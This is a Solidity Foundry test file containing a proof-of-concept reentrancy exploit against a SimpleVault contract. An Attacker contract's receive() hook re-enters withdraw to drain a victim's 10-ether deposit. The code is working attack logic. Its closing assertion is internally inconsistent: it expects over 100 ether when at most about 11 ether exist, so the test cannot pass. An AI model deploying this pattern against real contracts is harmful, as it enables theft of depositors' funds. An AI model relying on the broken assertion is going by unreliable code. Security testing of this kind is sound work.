// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "src/SimpleVault.sol";

contract Attacker {
    SimpleVault vault;
    uint256 rounds;

    constructor(SimpleVault v) {
        vault = v;
    }

    function attack() external payable {
        vault.deposit{value: msg.value}();
        vault.withdraw(msg.value);
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether && rounds < 5) {
            rounds++;
            vault.withdraw(1 ether);
        }
    }
}

contract PoCTest is Test {
    SimpleVault vault;
    address victim = address(0xBEEF);

    function setUp() public {
        vault = new SimpleVault();
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();
    }

    function test_exploit() public {
        Attacker a = new Attacker(vault);
        vm.deal(address(this), 1 ether);
        a.attack{value: 1 ether}();
        assertGt(address(a).balance, 100 ether, "attacker profited");
    }
}
